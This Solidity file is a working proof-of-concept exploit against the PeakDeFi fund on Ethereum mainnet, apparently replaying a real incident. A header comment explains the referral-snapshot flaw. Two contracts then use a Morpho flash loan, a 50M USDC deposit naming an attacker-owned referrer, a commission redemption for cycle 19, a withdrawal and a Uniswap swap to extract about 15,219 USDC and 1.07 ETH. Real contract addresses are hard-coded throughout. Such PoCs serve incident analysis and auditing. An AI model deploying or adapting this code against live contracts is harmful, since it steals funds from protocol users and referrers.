// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

// PeakDeFi referral-commission snapshot PoC (Ethereum mainnet, 2026-12-02).
//
// PeakDeFiLogic3.peakReferralCommissionOfAt pays a referrer
//   totalCommissionOfCycle(c) * balanceOfAt(referrer, managePhaseEndBlock(c))
//                             / totalSupplyAt(managePhaseEndBlock(c))
// nextPhase() sets managePhaseEndBlock(c) = block.number the instant it closes cycle c's
// Manage phase, so the referral-weight snapshot for the just-closed cycle is the CURRENT
// block. depositUSDC(amount, referrer) mints the caller-chosen referrer peakReferralToken in
// that same block, and MiniMe balanceOfAt/totalSupplyAt read live post-deposit values at the
// current block. A 50M USDC deposit therefore mints the referrer ~99.9995% of the referral
// supply AT the closed cycle's snapshot, so redeeming that cycle pays it essentially the whole
// commission pool. withdrawUSDC then burns the weight, so it only ever existed for the redeem.
//
// Cheatcode-free: one fresh contract takes a real Morpho Blue flash loan for the 50M working
// capital, drives the real verified PeakDeFi fund with typed calls, swaps part of the commission
// to WETH on Uniswap V3, and repays. No vm.*, no mocks, no console. Deployed at the attacker's
// nonce-0 address. Nets 15,218.952321 USDC + ~1.068324894 ETH, matching the on-chain tx.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function withdraw(uint256) external;
}

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPeakFund {
    function nextPhase() external;
    function depositUSDC(uint256 amount, address referrer) external;
    function withdrawUSDC(uint256 amount) external;
    function peakReferralRedeemCommissionForCycle(uint256 cycle) external;
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256);
}

// The attacker-controlled referrer. depositUSDC mints it the peakReferralToken weight, so it is
// the address that redeems cycle 19 and the address PeakReward pays the level-0 commission to.
// It forwards everything it receives back to the exploit contract that deployed it.
contract Referrer {
    address internal immutable owner;

    constructor() {
        owner = msg.sender;
    }

    function redeem(IPeakFund fund, IERC20 usdc, uint256 cycle) external {
        fund.peakReferralRedeemCommissionForCycle(cycle);
        usdc.transfer(owner, usdc.balanceOf(address(this)));
    }
}

contract Exploit {
    IMorpho internal constant MORPHO = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IWETH internal constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    ISwapRouter internal constant ROUTER = ISwapRouter(0xE592427A0AEce92De3Edee1F18E0157C05861564);
    IPeakFund internal constant FUND = IPeakFund(0x07cDB44fA1E7eCEb638c12A3451A3Dc9CE1400e4);

    uint256 internal constant CYCLE = 19;
    uint256 internal constant LOAN = 50_000_000e6; // 50M USDC, same as on-chain
    uint256 internal constant SWAP_IN = 1_690_994_702; // USDC swapped to WETH on-chain

    Referrer public referrer;

    function run() external {
        referrer = new Referrer();
        // Close cycle 19's Manage phase. This snapshots the referral weight at THIS block, the
        // bug's heart: the weight for an already-closed cycle is read at the current block.
        FUND.nextPhase();
        // Working capital is a real Morpho Blue flash loan (zero fee); control returns in the callback.
        MORPHO.flashLoan(address(USDC), LOAN, "");
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MORPHO), "only morpho");

        // Deposit the borrowed 50M naming our referrer: mints it ~all of the referral weight at
        // the snapshot block, so the closed cycle now "belongs" to the referrer.
        USDC.approve(address(FUND), assets);
        FUND.depositUSDC(assets, address(referrer));

        // Redeem cycle 19 off the inflated weight; the referrer forwards its USDC to us.
        referrer.redeem(FUND, USDC, CYCLE);

        // Pull the principal back out, burning the shares and the referral weight.
        FUND.withdrawUSDC(assets);

        // Swap part of the commission to WETH (UniV3 0.05%) and unwrap, mirroring the ETH leg.
        USDC.approve(address(ROUTER), SWAP_IN);
        ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: address(USDC),
                tokenOut: address(WETH),
                fee: 500,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: SWAP_IN,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        WETH.withdraw(WETH.balanceOf(address(this)));

        // Repay the flash loan (Morpho pulls it back; zero fee).
        USDC.approve(address(MORPHO), assets);
    }

    receive() external payable {}
}
